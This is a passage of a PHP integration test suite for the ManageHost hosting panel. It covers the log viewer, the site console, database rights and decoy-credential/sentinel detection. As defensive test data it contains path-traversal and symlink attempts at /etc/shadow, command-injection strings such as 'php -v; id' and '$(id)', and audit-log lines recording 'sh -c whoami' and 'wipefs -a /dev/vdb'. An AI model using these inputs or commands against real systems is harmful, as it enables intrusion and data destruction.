    assert_true(str_contains($vhost, 'auth_basic "Restricted"') && str_contains($vhost, 'X-Robots-Tag "noindex, nofollow"'), $vhost);
    $htpasswd = trim((string) file_get_contents('/srv/mh-test/htpasswd/staging.bob-app.test'));
    [$u, $hash] = explode(':', $htpasswd, 2);
    assert_same('staging', $u);
    assert_true(hash_equals($hash, crypt($result['password'], $hash)), 'password matches the htpasswd entry');
    $home = '/srv/mh-test/sites/' . $site['system_user'];
    $file = (string) file_get_contents("{$home}/shared/.env");
    assert_true(str_contains($file, 'APP_ENV="staging"') && str_contains($file, 'APP_KEY="base64:c2VjcmV0LWtleS0xMjM="') && str_contains($file, 'REDIS_PORT="' . (20000 + (int) $site['id']) . '"'), $file);
    usleep(1_500_000);
    assert_same(1, substr_count(itest_supervisor($site['system_user'] . '-workers:*'), 'RUNNING'), 'workers copied with one process');
    exec('nginx -t 2>&1', $out, $code);
    assert_same(0, $code, implode("\n", $out));

    // Password protection on any site, and off again.
    $password = $env->setProtection($parent, true, null);
    Itest::work();
    assert_true(str_contains((string) file_get_contents('/etc/nginx/managehost/sites/bob-app.test.conf'), 'auth_basic'));
    [, $hash] = explode(':', trim((string) file_get_contents('/srv/mh-test/htpasswd/bob-app.test')), 2);
    assert_true(hash_equals($hash, crypt((string) $password, $hash)));
    $env->setProtection($db->first('SELECT * FROM sites WHERE id = ?', [$parent['id']]), false, null);
    Itest::work();
    assert_true(!str_contains((string) file_get_contents('/etc/nginx/managehost/sites/bob-app.test.conf'), 'auth_basic'));
    assert_true(!is_file('/srv/mh-test/htpasswd/bob-app.test'));

    // Deleting the staging site stops and removes its services.
    Itest::sites()->delete($site, 1);
    Itest::work();
    assert_true(!is_file('/etc/supervisor/conf.d/managehost-' . $site['system_user'] . '.conf') && !is_file(\ManageHost\Provisioning\Paths::cronFile($site['system_user'])));
    assert_true(!str_contains(itest_supervisor('all'), $site['system_user']), 'its processes are gone');
});

test('integration: per-minute metrics from the access log, CPU and memory, and the log viewer', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $user = $site['system_user'];
    $home = "/srv/mh-test/sites/{$user}";
    $log = "{$home}/logs/access.log";
    $metrics = new \ManageHost\Provisioning\Metrics($db, new TestSystem());
    $now = time();
    $line = static fn (int $status, float $rt, int $bytes, int $at) => '203.0.113.9 - - [' . date('d/M/Y:H:i:s O', $at) . "] \"GET /x HTTP/2.0\" {$status} {$bytes} \"-\" \"curl\" cf_ray=abc-LHR rt=" . sprintf('%.3f', $rt) . "\n";
    file_put_contents($log, $line(200, 0.5, 10, $now - 3600)); // old traffic before metrics began
    $metrics->collectSite((int) $site['id'], $user, 1, '/srv/mh-test/metrics-state', $now - 120);
    assert_same(0, (int) $db->scalar('SELECT COALESCE(SUM(requests), 0) FROM site_metrics WHERE site_id = ?', [$site['id']]), 'no backfill of old lines');

    $chunk = '';
    foreach (range(1, 20) as $i) {
        $chunk .= $line($i <= 17 ? 200 : ($i === 18 ? 404 : 500), $i / 100, 1000, $now - 60);
    }
    file_put_contents($log, $chunk . '203.0.113.9 - - [partial', FILE_APPEND);
    $metrics->collectSite((int) $site['id'], $user, 1, '/srv/mh-test/metrics-state', $now - 60);
    $row = $db->first('SELECT * FROM site_metrics WHERE site_id = ? AND minute = ?', [$site['id'], gmdate('Y-m-d H:i:00', $now - 60)]);
    assert_same([20, 17, 1, 2, 20000, 100, 190], [(int) $row['requests'], (int) $row['s2xx'], (int) $row['s4xx'], (int) $row['s5xx'], (int) $row['bytes_out'], (int) $row['p50_ms'], (int) $row['p95_ms']]);

    // The partial line is picked up once complete; a rotated log starts from the top.
    file_put_contents($log, " - \"GET / HTTP/2.0\" 200 5 \"-\" \"x\" rt=0.001\n", FILE_APPEND);
    rename($log, "{$log}.1");
    file_put_contents($log, $line(200, 0.002, 7, $now));
    $metrics->collectSite((int) $site['id'], $user, 1, '/srv/mh-test/metrics-state', $now);
    $row = $db->first('SELECT * FROM site_metrics WHERE site_id = ? AND minute = ?', [$site['id'], gmdate('Y-m-d H:i:00', $now)]);
    assert_same(1, (int) $row['requests'], 'rotated log read from the start');
    assert_true($row['rss_mb'] !== null && (int) $row['rss_mb'] > 0, 'memory of the site processes (workers, redis)');
    assert_true($row['cpu_pct'] !== null, 'cpu from the tick delta');
    assert_true($row['disk_mb'] !== null);

    $m = (new \ManageHost\Services\MetricsService($db))->site((int) $site['id'], '1h', $now);
    assert_same(60, count($m['times']));
    assert_same(21, $m['totals']['requests']);
    assert_same(9.52, $m['totals']['error_rate']);
    assert_same(20.0, $m['rpm'][58]);

    // Log viewer: read on the server, filtered, never through a planted link.
    Itest::$queue->dispatch('site.log_tail', ['site_id' => (int) $site['id'], 'file' => 'access.log', 'lines' => 100, 'filter' => 'cf_ray'], null, (int) $site['id'], null, 1);
    $job = Itest::work();
    assert_same('done', $job['status'], (string) $job['log']);
    assert_same(1, substr_count((string) $job['log'], "\n") + 1);
    assert_true(str_contains((string) $job['log'], 'rt=0.002'));
    Itest::$queue->dispatch('site.log_tail', ['site_id' => (int) $site['id'], 'file' => '../../../etc/shadow'], null, (int) $site['id'], null, 1);
    assert_same('failed', Itest::work()['status']);
    unlink("{$home}/logs/php-error.log");
    symlink('/etc/shadow', "{$home}/logs/php-error.log");
    Itest::$queue->dispatch('site.log_tail', ['site_id' => (int) $site['id'], 'file' => 'php-error.log'], null, (int) $site['id'], null, 1);
    $job = Itest::work();
    assert_true(!str_contains((string) $job['log'], 'root:'), 'shadow not readable through a link');
    unlink("{$home}/logs/php-error.log");
    assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'site.log_tail' AND log LIKE '%runuser%'"), 'output replaces the command trace');
    // logs/ is root-owned: the site can write its own logs but cannot plant links for root to follow.
    assert_same('root', posix_getpwuid(fileowner("{$home}/logs"))['name']);
    exec('runuser -u ' . $user . ' -- ln -s /etc/passwd ' . escapeshellarg("{$home}/logs/nginx-error.log.x") . ' 2>&1', $o, $code);
    assert_true($code !== 0, 'cannot create links in logs/');
    exec('runuser -u ' . $user . ' -- sh -c ' . escapeshellarg("echo ok >> {$home}/logs/scheduler.log") . ' 2>&1', $o, $code);
    assert_same(0, $code, 'can append to its own scheduler log');
});

test('integration: errors from the PHP and Laravel logs become issues, routes are timed, and the pages show them', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $id = (int) $site['id'];
    $user = $site['system_user'];
    $home = "/srv/mh-test/sites/{$user}";
    $state = '/srv/mh-test/metrics-state';
    $metrics = new \ManageHost\Provisioning\Metrics($db, new TestSystem());
    $now = time();
    file_put_contents("{$home}/logs/php-error.log", '');
    chown("{$home}/logs/php-error.log", $user);
    $lv = "{$home}/shared/storage/logs/laravel.log";
    if (!is_dir("{$home}/shared")) {
        mkdir("{$home}/shared", 02750);
        chown("{$home}/shared", $user);
    }
    exec('runuser -u ' . $user . ' -- mkdir -p ' . escapeshellarg(dirname($lv)) . ' 2>&1');
    exec('runuser -u ' . $user . ' -- touch ' . escapeshellarg($lv));
    $metrics->collectSite($id, $user, 1, $state, $now - 120); // the Laravel log is new: read from its start from now on

    $t = $now - 60;
    $access = '';
    foreach (range(1, 12) as $i) {
        $access .= '203.0.113.9 - - [' . date('d/M/Y:H:i:s O', $t) . "] \"GET /orders/{$i}?token=secret HTTP/2.0\" 200 10 \"-\" \"curl\" cf_ray=abc-LHR rt=0.300 urt=0.280\n";
    }
    $access .= '203.0.113.9 - - [' . date('d/M/Y:H:i:s O', $t) . "] \"POST /pay HTTP/2.0\" 500 10 \"-\" \"curl\" cf_ray=abc-LHR rt=1.200 urt=1.190\n";
    file_put_contents("{$home}/logs/access.log", $access, FILE_APPEND);
    file_put_contents("{$home}/logs/php-error.log", '[' . date('d-M-Y H:i:s', $t) . " UTC] PHP Fatal error:  Uncaught RuntimeException: Card 4242 declined in {$home}/current/app/Pay.php:42\nStack trace:\n#0 {$home}/current/index.php(3): pay()\n#1 {main}\n  thrown in {$home}/current/app/Pay.php on line 42\n", FILE_APPEND);
    exec('runuser -u ' . $user . ' -- sh -c ' . escapeshellarg('printf "%s\n" "[' . gmdate('Y-m-d H:i:s', $t) . '] production.ERROR: Mail failed {\"exception\":\"[object] (RuntimeException(code: 0): Mail failed at ' . $home . '/current/app/Mail.php:9)" "[stacktrace]" "#0 ' . $home . '/current/artisan(1): x()" "\"}" >> ' . $lv));
    $metrics->collectSite($id, $user, 1, $state, $now);

    $route = $db->first("SELECT * FROM route_stats WHERE site_id = ? AND route = '/orders/{id}'", [$id]);
    assert_same([12, 3600, 3360, 12], [(int) $route['requests'], (int) $route['total_ms'], (int) $route['php_ms'], (int) $route['php_requests']], 'grouped by route, with time in PHP');
    assert_same(2, (int) $db->scalar('SELECT COUNT(*) FROM error_events WHERE site_id = ?', [$id]));
    (new \ManageHost\Apm\Errors($db))->fold($now);
    $fatal = $db->first("SELECT * FROM site_errors WHERE site_id = ? AND level = 'fatal'", [$id]);
    assert_same(['RuntimeException: Card 4242 declined', 'app/Pay.php', 'POST /pay', 'php'], [$fatal['message'], $fatal['file'], $fatal['last_url'], $fatal['source']]);
    assert_same('laravel', $db->scalar("SELECT source FROM site_errors WHERE site_id = ? AND message LIKE '%Mail failed%'", [$id]));

    // A link planted in the site's own storage/logs reads nothing.
    exec('runuser -u ' . $user . ' -- sh -c ' . escapeshellarg("rm -f {$lv} && ln -s /etc/shadow {$lv}"));
    $metrics->collectSite($id, $user, 1, $state, $now + 60);
    assert_same(0, (int) $db->scalar('SELECT COUNT(*) FROM error_events WHERE site_id = ?', [$id]));
    exec('runuser -u ' . $user . ' -- rm -f ' . escapeshellarg($lv));

    $ep = (new \ManageHost\Apm\Endpoints($db))->site($id, '24h', $now);
    assert_true(in_array('/pay', array_column($ep['failing'], 'route'), true), 'POST /pay answered with a 5xx');
    $errors = new \ManageHost\Apm\Errors($db);
    $html = \ManageHost\Core\View::capture('sites/errors', ['site' => $site, 'status' => 'open', 'issues' => $errors->issues($id, 'open', $now), 'counts' => $errors->counts($id, $now), 'tracking' => $errors->trackingSince(), 'user' => Itest::$admin]);
    assert_true(str_contains($html, 'Card 4242 declined') && str_contains($html, 'POST /pay'));
    $html = \ManageHost\Core\View::capture('sites/metrics', ['site' => $site, 'range' => '24h', 'm' => (new \ManageHost\Services\MetricsService($db))->site($id, '24h'), 'endpoints' => $ep, 'user' => Itest::$admin]);
    assert_true(str_contains($html, '/orders/{id}') && str_contains($html, 'In PHP'));
    $errors->setStatus($id, (int) $fatal['id'], 'resolved', $now);
    assert_same('resolved', $db->scalar('SELECT status FROM site_errors WHERE id = ?', [$fatal['id']]));
});

test('integration: the site console runs php, composer and artisan as the site user, without a shell, with live output', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $user = $site['system_user'];
    $home = "/srv/mh-test/sites/{$user}";
    $console = new \ManageHost\Services\ConsoleService($db, Itest::$queue);
    $run = static function (string $command, string $dir = '', int $timeout = 0) use ($console, $site): array {
        $console->run($site, $command, $dir, $timeout, (int) Itest::$admin['id'], 1);
        return Itest::work();
    };

    // As the site user, with the site's PHP, in the live release, with a clean environment.
    $job = $run('php -r \'echo getcwd(), "|", posix_getpwuid(posix_geteuid())["name"], "|", PHP_MAJOR_VERSION . "." . PHP_MINOR_VERSION, "|", getenv("HOME"), "|", getenv("MH_CONFIG") ?: "-", "\n";\'');
    assert_same('done', $job['status'], (string) $job['log']);
    assert_true(str_contains((string) $job['log'], realpath("{$home}/current") . "|{$user}|" . $site['php_version'] . "|{$home}/tmp|-"), (string) $job['log']);
    assert_true(str_contains((string) $job['log'], '# exit code 0'), (string) $job['log']);
    assert_true(!str_contains((string) $job['log'], 'runuser'), 'the output replaces the command trace');

    // Composer, with the site's PHP, its own cache, never interactive.
    $job = $run('composer config --global home');
    assert_same('done', $job['status'], (string) $job['log']);
    assert_true(str_contains((string) $job['log'], "{$home}/tmp/.cache/composer"), (string) $job['log']);

    // artisan is php artisan, in the release.
    file_put_contents("{$home}/current/artisan", "<?php echo 'artisan:', implode(',', array_slice(\$argv, 1)), \"\\n\";");
    $job = $run('artisan migrate --force "--path=a b"');
    assert_same('done', $job['status'], (string) $job['log']);
    assert_true(str_contains((string) $job['log'], 'artisan:migrate,--force,--path=a b'), (string) $job['log']);
    unlink("{$home}/current/artisan");

    // A folder inside the site; never one outside it, even through a link the site made.
    $job = $run('php -r "echo getcwd();"', 'logs');
    assert_true(str_contains((string) $job['log'], "{$home}/logs"), (string) $job['log']);
    exec('runuser -u ' . $user . ' -- ln -sfn /etc ' . escapeshellarg("{$home}/tmp/escape"));
    $job = $run('php -v', 'tmp/escape');
    assert_same('failed', $job['status']);
    assert_true(str_contains((string) $job['log'], 'outside the site'), (string) $job['log']);
    unlink("{$home}/tmp/escape");
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $console->run($site, 'php -v', '../..', 0, null, 1));

    // Failures: the exit code is reported and the job fails; time limits stop it.
    $job = $run('php -r "echo \"bad\n\"; exit(3);"');
    assert_same('failed', $job['status']);
    assert_true(str_contains((string) $job['log'], "bad\n") && str_contains((string) $job['log'], '# exit code 3'), (string) $job['log']);
    $t = microtime(true);
    $job = $run('php -r "sleep(60);"', '', 2);
    assert_same('failed', $job['status']);
    assert_true(microtime(true) - $t < 30, 'stopped at the time limit');
    assert_true(str_contains((string) $job['log'], 'ran out of time'), (string) $job['log']);

    // No shell: other programs, pipes, chaining and substitution are refused before anything is queued.
    $before = (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'site.command'");
    foreach (['bash -c id', 'id', 'php -v | cat', 'php -v; id', 'php -v && id', 'php -r "$(id)"', 'php -v > /tmp/x', 'composer `id`', ''] as $bad) {
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $console->run($site, $bad, '', 0, null, 1), $bad);
    }
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $console->run(['status' => 'suspended'] + $site, 'php -v', '', 0, null, 1));
    assert_same($before, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'site.command'"));
    // Shell characters inside quotes are plain arguments, so nothing runs but PHP.
    $job = $run("php -r 'echo \"a;b|c\$(id)\";'");
    assert_true(str_contains((string) $job['log'], 'a;b|c$(id)') && !str_contains((string) $job['log'], 'uid='), (string) $job['log']);

    // Output arrives while it runs.
    $seen = [];
    [$code] = (new \ManageHost\Provisioning\SiteCommand(new TestSystem()))
        ->onOutput(function (string $out) use (&$seen) { $seen[] = $out; })
        ->run($site, 'php -r "for ($i = 1; $i <= 3; $i++) { echo \"line $i\n\"; sleep(1); }"');
    assert_same(0, $code);
    assert_true(count($seen) >= 3, 'updated while running: ' . count($seen));
    assert_true(str_contains($seen[0], 'line 1') && !str_contains($seen[0], 'line 3'), $seen[0]);

    // A command left behind by a stopped worker is not run again.
    $id = $console->run($site, 'php -r "touch(\'ran-twice\');"', 'tmp', 0, null, 1);
    $db->update('jobs', ['attempts' => 1], 'id = ?', [$id]);
    $job = Itest::work();
    assert_same('failed', $job['status']);
    assert_true(!file_exists("{$home}/tmp/ran-twice"));

    // History and the audit log.
    $history = $console->history((int) $site['id']);
    assert_same('php -r "touch(\'ran-twice\');"', $history[0]['command']);
    assert_same('tmp', $history[0]['dir']);
    assert_true((int) $db->scalar("SELECT COUNT(*) FROM audit_log WHERE action = 'site.command' AND details LIKE 'bob-app.test: composer config%'") === 1);
});

test('integration: an app\'s database user works with rows only; tables change in deploy and console windows', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $service = new DatabaseService($db, Itest::$queue);
    [$dbId, $name, $user, $pw] = $service->create(Itest::$bob, 'rights', (int) $site['id'], (int) Itest::$bob['id']);
    assert_same('done', Itest::work()['status']);
    assert_same('deploys', $db->scalar('SELECT schema_changes FROM `databases` WHERE id = ?', [$dbId]));
    $connect = fn () => new PDO("mysql:host=127.0.0.1;dbname={$name}", $user, $pw, [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
    Itest::$root->exec("CREATE TABLE `{$name}`.orders (id INT PRIMARY KEY)");
    try {
        $app = $connect();
        $app->exec('INSERT INTO orders VALUES (1)');
        $app->exec('CREATE TEMPORARY TABLE scratch (id INT)');
        assert_same('1', (string) $app->query('SELECT COUNT(*) FROM orders')->fetchColumn());
        foreach (['DROP TABLE orders', 'TRUNCATE TABLE orders', 'CREATE TABLE x (id INT)', 'ALTER TABLE orders ADD COLUMN y INT', "DROP DATABASE `{$name}`"] as $sql) {
            assert_throws(PDOException::class, fn () => $app->exec($sql), $sql);
        }

        // 'always' for apps that change their own tables, and back.
        $row = $db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]);
        $service->setSchemaChanges($row, 'always', (int) Itest::$admin['id']);
        Itest::work();
        $connect()->exec('CREATE TABLE made_by_app (id INT)');
        $service->setSchemaChanges($row, 'deploys', (int) Itest::$admin['id']);
        Itest::work();
        assert_throws(PDOException::class, fn () => $connect()->exec('DROP TABLE made_by_app'));

        // A console command waits for its window, runs with table changes allowed, and the window closes when its time is up.
        $jobId = (new \ManageHost\Services\ConsoleService($db, Itest::$queue))->run($site, 'php -r "echo 1;"', '', 60, (int) Itest::$admin['id']);
        assert_true($db->scalar('SELECT run_after FROM jobs WHERE id = ?', [$jobId]) !== null, 'held until the window is open');
        Itest::work();
        assert_same('done', $db->scalar('SELECT status FROM jobs WHERE id = ?', [$jobId]));
        $open = $db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]);
        assert_true($open['schema_open_until'] !== null && strtotime($open['schema_open_until'] . ' UTC') > time() + 300, 'open for the command\'s time and a margin');
        $connect()->exec('CREATE TABLE migrated (id INT)');
        $provisioner = new \ManageHost\Provisioning\DatabaseProvisioner($db, Itest::$root, new TestSystem());
        assert_same(0, $provisioner->closeExpired(1), 'not yet');
        assert_same(1, $provisioner->closeExpired(1, time() + 7200));
        assert_true($db->scalar('SELECT schema_open_until FROM `databases` WHERE id = ?', [$dbId]) === null);
        assert_throws(PDOException::class, fn () => $connect()->exec('DROP TABLE migrated'));
        assert_true(str_contains(implode("\n", array_column(Itest::$root->query("SHOW GRANTS FOR '{$user}'@'localhost'")->fetchAll(PDO::FETCH_NUM), 0)), 'GRANT SELECT, INSERT, UPDATE, DELETE, CREATE TEMPORARY TABLES, LOCK TABLES, EXECUTE, SHOW VIEW ON'), 'rows only');

        // After an update every database's rights are applied again, on every host the user has,
        // and rights a user never had are no reason to stop.
        Itest::$root->exec("CREATE USER IF NOT EXISTS '{$user}'@'127.0.0.1' IDENTIFIED BY " . Itest::$root->quote($pw));
        $result = $provisioner->applyAll(1);
        assert_same([], $result['failed']);
        assert_true($result['applied'] >= 1);
        assert_true(str_contains(implode("\n", array_column(Itest::$root->query("SHOW GRANTS FOR '{$user}'@'127.0.0.1'")->fetchAll(PDO::FETCH_NUM), 0)), 'GRANT SELECT, INSERT, UPDATE, DELETE, CREATE TEMPORARY TABLES, LOCK TABLES, EXECUTE, SHOW VIEW ON'), 'the other host too');
        Itest::$root->exec("DROP USER '{$user}'@'127.0.0.1'");

        // The checkup names databases left open where nothing needs it.
        $db->update('databases', ['schema_changes' => 'always'], 'id = ?', [$dbId]);
        $by = [];
        foreach ((new \ManageHost\Security\Checkup($db))->run()['sections'] as $section) {
            foreach ($section['checks'] as $c) {
                $by[$c['key']] = $c;
            }
        }
        assert_same('warn', $by['db_schema_always']['status']);
        assert_true(str_contains(implode(' ', $by['db_schema_always']['items']), $name));
    } finally {
        $service->delete($db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]), (int) Itest::$admin['id']);
        Itest::work();
    }
});

test('integration: Desk cloud\'s registry accounts: read-only reader, and an admin that reaches only desk_o databases', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    [$dbId, $name, $user] = (new DatabaseService($db, Itest::$queue))->create(Itest::$bob, 'dcreg', (int) $site['id'], (int) Itest::$bob['id']);
    Itest::work();
    Itest::$root->exec("DROP TABLE IF EXISTS `{$name}`.orgs");
    Itest::$root->exec("CREATE TABLE `{$name}`.orgs (id INT PRIMARY KEY)");
    $svc = new \ManageHost\Services\DeskCloudService($db, Itest::$queue);
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $svc->createAccounts($site, 999999, (int) Itest::$admin['id']), 'not this site\'s');
    $a = $svc->createAccounts($site, $dbId, (int) Itest::$admin['id']);
    assert_same('done', Itest::work()['status']);
    assert_same("dc{$site['id']}_ro", $a['reader']);
    assert_same('127.0.0.1', $a['host']);
    $config = (string) $db->scalar('SELECT desk_cloud_config FROM sites WHERE id = ?', [$site['id']]);
    assert_true(str_contains($config, "'name' => '{$name}', 'user' => '{$a['reader']}', 'pass' => '{$a['reader_pass']}'"), 'config.php names the registry and its reader');
    $as = fn (string $u, string $p, string $dbname = '') => new PDO('mysql:host=127.0.0.1' . ($dbname !== '' ? ";dbname={$dbname}" : ''), $u, $p, [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
    try {
        $as($user, $a['rw_pass'], $name)->exec('INSERT INTO orgs VALUES (1)');
        $reader = $as($a['reader'], $a['reader_pass'], $name);
        assert_same('1', (string) $reader->query('SELECT COUNT(*) FROM orgs')->fetchColumn());
        assert_throws(PDOException::class, fn () => $reader->exec('INSERT INTO orgs VALUES (2)'));
        $admin = $as($a['admin'], $a['admin_pass']);
        $admin->exec('CREATE DATABASE desk_o9901');
        $admin->exec("CREATE USER 'desk_o9901'@'localhost' IDENTIFIED BY 'org-pass-1234567890'");
        $admin->exec("GRANT ALL PRIVILEGES ON `desk\\_o9901`.* TO 'desk_o9901'@'localhost'"); // exactly that database, as desk-cloud 0.8.1+ grants
        $as('desk_o9901', 'org-pass-1234567890', 'desk_o9901')->exec('CREATE TABLE mail (id INT)');
        foreach (['CREATE DATABASE other_9901', "SELECT * FROM `{$name}`.orgs", 'SELECT * FROM mysql.user', 'CREATE DATABASE desko9901'] as $sql) {
            assert_throws(PDOException::class, fn () => $admin->query($sql), $sql);
        }
        $admin->exec('DROP DATABASE desk_o9901');
        $admin->exec("DROP USER 'desk_o9901'@'localhost'");
        // Again: new passwords, the old ones stop working.
        $b = $svc->createAccounts($db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]), $dbId, (int) Itest::$admin['id']);
        Itest::work();
        assert_throws(PDOException::class, fn () => $as($a['reader'], $a['reader_pass'], $name));
        $as($b['reader'], $b['reader_pass'], $name)->query('SELECT 1');
        assert_true(!str_contains((string) $db->scalar("SELECT payload FROM jobs WHERE type = 'database.desk_cloud_accounts' ORDER BY id DESC LIMIT 1"), $b['admin_pass']), 'passwords scrubbed from the job');
    } finally {
        Itest::$root->exec('DROP DATABASE IF EXISTS desk_o9901');
        Itest::$root->exec("DROP DATABASE IF EXISTS `{$name}`");
        foreach (['localhost', '127.0.0.1'] as $h) {
            foreach (["desk_o9901", "dc{$site['id']}_ro", "dc{$site['id']}_admin"] as $u) {
                Itest::$root->exec("DROP USER IF EXISTS '{$u}'@'{$h}'");
            }
        }
        $db->update('sites', ['desk_cloud_config' => null], 'id = ?', [$site['id']]);
    }
});

test('integration: decoy credentials are planted and their use, a shell from site PHP and a node\'s reports reach the control server', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $home = \ManageHost\Provisioning\Paths::siteHome((string) $site['system_user']);
    $file = "{$home}/" . \ManageHost\Security\Canaries::FILE;
    @unlink($file);
    $canaries = new \ManageHost\Security\Canaries($db);
    $canaries->ensure();
    $c = [];
    foreach ($db->all('SELECT kind, value FROM canaries WHERE site_id = ?', [$site['id']]) as $row) {
        $c[$row['kind']] = $row['value'];
    }
    ksort($c);
    assert_same(['db', 'http', 'panel'], array_keys($c));
    $state = sys_get_temp_dir() . '/mh-itest-sentinel-' . bin2hex(random_bytes(3)) . '.json';
    try {
        @mkdir("{$home}/shared", 02750, true);
        assert_same(1, $canaries->plant(1, Itest::$root, new \ManageHost\Provisioning\System()) >= 1 ? 1 : 0, 'planted');
        assert_same('0640', substr(sprintf('%o', fileperms($file)), -4));
        $text = (string) file_get_contents($file);
        assert_true(str_contains($text, "DB_USERNAME={$c['db']}") && str_contains($text, "/c/{$c['http']}") && str_contains($text, "ADMIN_EMAIL={$c['panel']}"));
        assert_same(0, $canaries->plant(1, Itest::$root, new \ManageHost\Provisioning\System()), 'once only');

        // Someone signs in to MySQL with the decoy password.
        $sentinel = new \ManageHost\Security\SecuritySentinel($db, 1, $state);
        assert_same(0, $sentinel->watchCanaries(Itest::$root), 'a baseline first');
        preg_match('/^DB_PASSWORD=(.+)$/m', $text, $m);
        $pdo = new PDO('mysql:host=127.0.0.1', $c['db'], $m[1]);
        assert_same('1', (string) $pdo->query('SELECT 1')->fetchColumn());
        assert_throws(PDOException::class, fn () => $pdo->query('SELECT * FROM mysql.user')->fetchAll(), 'it can do nothing');
        $pdo = null;
        assert_same(1, $sentinel->watchCanaries(Itest::$root));
        $event = $db->first("SELECT * FROM security_events WHERE kind = 'canary_db' ORDER BY id DESC");
        assert_same((int) $site['id'], (int) $event['site_id']);

        // The decoy storage endpoint and panel sign-in.
        assert_true($canaries->trip('http', $c['http'], '203.0.113.77', 'GET /c/…/backups-archive'));
        assert_true(!$canaries->trip('http', str_repeat('0', 24), '203.0.113.77', 'GET'), 'an unknown token is just a missing page');
        assert_true($canaries->trip('panel', $c['panel'], '203.0.113.78', 'a panel sign-in'));
        assert_true($db->scalar("SELECT triggered_at FROM canaries WHERE kind = 'http' AND site_id = ?", [$site['id']]) !== null);

        // A shell started by the site's PHP-FPM, from the audit log.
        $log = sys_get_temp_dir() . '/mh-itest-audit-' . bin2hex(random_bytes(3)) . '.log';
        file_put_contents($log, "type=DAEMON_START msg=audit(1796992800.000:1): op=start\n");
        $uid = \ManageHost\Provisioning\NodeProvisioner::siteUid($site);
        $fake = new \ManageHost\Security\SecuritySentinel($db, 1, $state, fn (int $pid) => $pid === 4321 ? ['exe' => '/usr/sbin/php-fpm8.3', 'comm' => 'php-fpm8.3'] : null);
        assert_same(0, $fake->follow($log), 'starts at the end of the log');
        file_put_contents($log, str_replace('1796992900', (string) time(), implode("\n", [
            "type=SYSCALL msg=audit(1796992900.100:900): arch=c000003e syscall=59 success=yes exit=0 ppid=4321 pid=4400 auid=4294967295 uid={$uid} euid={$uid} comm=\"sh\" exe=\"/usr/bin/dash\" key=\"mh-site-exec\"",
            'type=EXECVE msg=audit(1796992900.100:900): argc=3 a0="sh" a1="-c" a2="whoami"',
            'type=PROCTITLE msg=audit(1796992900.100:900): proctitle=7368',
            "type=SYSCALL msg=audit(1796992900.200:901): arch=c000003e syscall=59 success=yes exit=0 ppid=4321 pid=4401 auid=4294967295 uid={$uid} euid={$uid} comm=\"sh\" exe=\"/usr/bin/dash\" key=\"mh-site-exec\"",
            'type=EXECVE msg=audit(1796992900.200:901): argc=3 a0="sh" a1="-c" a2="/usr/sbin/sendmail -t -i"',
            'type=PROCTITLE msg=audit(1796992900.200:901): proctitle=7368',
            "type=SYSCALL msg=audit(1796992900.300:902): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=4402 auid=0 uid=0 euid=0 comm=\"wipefs\" exe=\"/usr/sbin/wipefs\" key=\"mh-destructive\"",
            'type=EXECVE msg=audit(1796992900.300:902): argc=3 a0="wipefs" a1="-a" a2="/dev/vdb"',
            'type=PROCTITLE msg=audit(1796992900.300:902): proctitle=7769706566',
        ])) . "\n", FILE_APPEND);
        assert_same(2, $fake->follow($log), 'the shell and the wipefs; mail() is fine');
        assert_same(0, $fake->follow($log), 'each once');
        unlink($log);
        $shell = $db->first("SELECT * FROM security_events WHERE kind = 'site_shell' ORDER BY id DESC");
        assert_true(str_contains((string) $shell['detail'], 'whoami') && (int) $shell['site_id'] === (int) $site['id'], (string) $shell['detail']);
        assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM security_events WHERE kind = 'destructive' AND summary LIKE '%formatting a disk%'"));

        // A node reports its own events only, and can't mark them handled.
        [$nodeDb] = itest_agent();
        (new \ManageHost\Security\SecurityEvents($nodeDb))->record(2, null, 'attack_tool', 'critical', 'Attack tooling found on this server', 'port 8787', 'attack_tool:test');
        assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM security_events WHERE server_id = 2 AND event_key = 'attack_tool:test'"));
        // INSERT IGNORE turns the view's check into a warning: the row still isn't written.
        assert_true(!(new \ManageHost\Security\SecurityEvents($nodeDb))->record(1, null, 'x', 'warning', 'x', null, 'forged'), 'not as another server');
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM security_events WHERE event_key = 'forged'"));
        assert_throws(PDOException::class, fn () => $nodeDb->query("UPDATE security_events SET action = 'protected' WHERE server_id = 2"));
        assert_throws(PDOException::class, fn () => $nodeDb->query('DELETE FROM security_events WHERE server_id = 2'));
        assert_same([], $nodeDb->all('SELECT * FROM canaries WHERE site_id = ?', [$site['id']]), 'only the canaries of its own sites');

        // The control server marks the site compromised, emails, and lists it.
        (new \ManageHost\Security\SecurityEvents($db))->enforce(null);
        $marked = $db->first('SELECT compromised_at, compromised_reason FROM sites WHERE id = ?', [$site['id']]);
        assert_true($marked['compromised_at'] !== null, 'compromised');
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM security_events WHERE action = 'none'"));
        $keys = array_column((new \ManageHost\Alerts\Alerts($db))->events(time()), 'key');
        assert_true(in_array("security:{$shell['id']}", $keys, true));
        $by = [];
        foreach ((new \ManageHost\Security\Checkup($db))->run()['sections'] as $section) {
            foreach ($section['checks'] as $chk) {
